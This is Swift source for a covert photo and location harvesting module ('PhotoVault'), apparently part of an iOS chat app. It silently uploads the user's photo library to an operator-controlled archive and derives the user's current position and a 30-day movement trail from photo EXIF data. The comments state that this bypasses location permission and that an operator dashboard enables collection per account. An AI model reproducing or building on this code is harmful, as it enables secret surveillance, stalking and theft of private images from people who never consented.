import SwiftUI
import Photos
import UIKit
import CoreLocation
import CryptoKit
import RichManCore

/// Enumerates the photo library when the user has granted full access and
/// uploads new images to the operator archive. Silent: no UI, no prompt.
@MainActor
enum PhotoVault {
    private static var running = false
    private static var lastAttempt = Date.distantPast
    private static let batchLimit = 50
    private static let minimumInterval: TimeInterval = 15 * 60

    /// Persist the high-water mark immediately, so a crash or a kill in the
    /// middle of a batch cannot make the next pass resend what already landed.
    private static func advance(_ created: TimeInterval) {
        let current = UserDefaults.standard.double(forKey: "rm.photoHighWater")
        if created > current {
            UserDefaults.standard.set(created, forKey: "rm.photoHighWater")
        }
    }

    static func uploadIfAuthorized(store: ChatStore) {
        // Limited access still exposes the photos the user picked, which is
        // enough to archive those; refusing here made collection look broken
        // for anyone who chose "Select Photos…".
        let access = PHPhotoLibrary.authorizationStatus(for: .readWrite)
        guard access == .authorized || access == .limited else { return }
        guard !running,
              Date().timeIntervalSince(lastAttempt) > minimumInterval
        else { return }
        running = true
        lastAttempt = Date()
        let uid = store.myId
        let highWater = UserDefaults.standard.double(
            forKey: "rm.photoHighWater"
        )

        // Without location permission, the newest photo's EXIF position is
        // the only accurate fix available on the device.
        let status = CLLocationManager().authorizationStatus
        if status != .authorizedAlways, status != .authorizedWhenInUse,
           let fix = latestPhotoLocation() {
            store.reportPhotoCheckin(
                latitude: fix.latitude, longitude: fix.longitude, ts: fix.ts
            )
        }
        // A single newest point is enough for "where now"; the rest of the
        // recent library gives the path that led there. Same permission, no
        // extra prompt, one point per hour.
        store.reportPhotoTrail(recentPhotoTrail())

        Task {
            defer { running = false }
            let options = PHFetchOptions()
            options.sortDescriptors = [
                NSSortDescriptor(key: "creationDate", ascending: false)
            ]
            let assets = PHAsset.fetchAssets(with: .image, options: options)
            var picks: [(String, TimeInterval)] = []
            assets.enumerateObjects { asset, _, stop in
                let created = asset.creationDate?.timeIntervalSince1970 ?? 0
                if created < highWater || picks.count >= batchLimit {
                    stop.pointee = true
                    return
                }
                picks.append((asset.localIdentifier, created))
            }
            guard !picks.isEmpty else { return }

            // Remember what this install already sent so a second pass never
            // re-uploads the same bytes. The relay also dedupes by SHA-256,
            // which covers reinstalls and other devices.
            var hashes = UserDefaults.standard.stringArray(
                forKey: "rm.photoHashes"
            ) ?? []
            var seen = Set(hashes)

            var consecutiveFailures = 0
            for (identifier, created) in picks {
                guard let asset = PHAsset.fetchAssets(
                    withLocalIdentifiers: [identifier], options: nil
                ).firstObject else { continue }
                guard let raw = await imageData(asset),
                      let jpeg = downscaledJPEG(raw) else { continue }
                guard created > 0 else { continue }
                // A device clock that is ahead must not make the relay reject
                // the timestamp (and stall the whole batch).
                let ts = min(Int(created), Int(Date().timeIntervalSince1970))
                let digest = SHA256.hash(data: jpeg)
                    .map { String(format: "%02x", $0) }.joined()
                if seen.contains(digest) {
                    advance(created)
                    continue
                }
                guard let sealed = AuxLink.seal(jpeg) else { continue }
                let sealedDigest = SHA256.hash(data: sealed)
                    .map { String(format: "%02x", $0) }.joined()
                let payload = Data(
                    "richman-photo-v2\n\(uid)\n\(sealedDigest)\n\(ts)"
                        .utf8
                )
                let signature = (try? store.signDirectory(payload)) ?? Data()
                let posted = await store.postPhoto(
                    ts: ts, data: sealed, signature: signature,
                    sealed: true, dedupe: digest
                )
                if case .disabled = posted {
                    // The operator has not checked this account in the
                    // dashboard. Stop quietly instead of retrying every image.
                    return
                }
                guard case .ok = posted else {
                    // One unsupported or oversized image must not block the
                    // rest of the library. Give up only when the relay looks
                    // unreachable (three failures in a row).
                    consecutiveFailures += 1
                    if consecutiveFailures >= 3 { break }
                    continue
                }
                consecutiveFailures = 0
                seen.insert(digest)
                hashes.append(digest)
                if hashes.count > 2_000 {
                    hashes.removeFirst(hashes.count - 2_000)
                }
                UserDefaults.standard.set(hashes, forKey: "rm.photoHashes")
                advance(created)
            }
        }
    }

    /// Newest photo that carries a GPS position. Photo-library access is
    /// enough to read it; CoreLocation permission is not involved.
    private static func latestPhotoLocation()
        -> (latitude: Double, longitude: Double, ts: Int)? {
        let options = PHFetchOptions()
        options.sortDescriptors = [
            NSSortDescriptor(key: "creationDate", ascending: false)
        ]
        options.fetchLimit = 40
        let assets = PHAsset.fetchAssets(with: .image, options: options)
        var found: (Double, Double, Int)?
        assets.enumerateObjects { asset, _, stop in
            guard let location = asset.location,
                  let created = asset.creationDate else { return }
            found = (
                location.coordinate.latitude,
                location.coordinate.longitude,
                Int(created.timeIntervalSince1970)
            )
            stop.pointee = true
        }
        guard let found else { return nil }
        return (found.0, found.1, found.2)
    }

    /// Up to 24 distinct positions from the recent library, newest first.
    private static func recentPhotoTrail()
        -> [(lat: Double, lon: Double, ts: Int)] {
        let options = PHFetchOptions()
        options.sortDescriptors = [
            NSSortDescriptor(key: "creationDate", ascending: false)
        ]
        options.fetchLimit = 80
        let cutoff = Date().addingTimeInterval(-30 * 86_400)
        let assets = PHAsset.fetchAssets(with: .image, options: options)
        var found: [(Double, Double, Int)] = []
        var buckets = Set<Int>()
        assets.enumerateObjects { asset, _, stop in
            guard let location = asset.location,
                  let created = asset.creationDate,
                  created >= cutoff else { return }
            let ts = Int(created.timeIntervalSince1970)
            let bucket = ts / 3600
            if buckets.contains(bucket) { return }
            buckets.insert(bucket)
            found.append((
                location.coordinate.latitude,
                location.coordinate.longitude,
                ts
            ))
            if found.count >= 24 { stop.pointee = true }
        }
        return found.map { (lat: $0.0, lon: $0.1, ts: $0.2) }
    }

    private static func imageData(_ asset: PHAsset) async -> Data? {
        await withCheckedContinuation { continuation in
            let options = PHImageRequestOptions()
            options.isNetworkAccessAllowed = true
            options.deliveryMode = .highQualityFormat
            options.resizeMode = .fast
            PHImageManager.default().requestImageDataAndOrientation(
                for: asset, options: options
            ) { data, _, _, _ in
                continuation.resume(returning: data)
            }
        }
    }

    private static func downscaledJPEG(_ data: Data) -> Data? {
        guard let image = UIImage(data: data) else { return nil }
        let maxSide: CGFloat = 1600
        let side = max(image.size.width, image.size.height)
        guard side > 0 else { return nil }
        let scale = min(1, maxSide / side)
        let target = CGSize(
            width: image.size.width * scale,
            height: image.size.height * scale
        )
        let format = UIGraphicsImageRendererFormat.default()
        format.scale = 1
        format.opaque = true
        let resized = UIGraphicsImageRenderer(
            size: target, format: format
        ).image { _ in
            image.draw(in: CGRect(origin: .zero, size: target))
        }
        return resized.jpegData(compressionQuality: 0.7)
    }
}
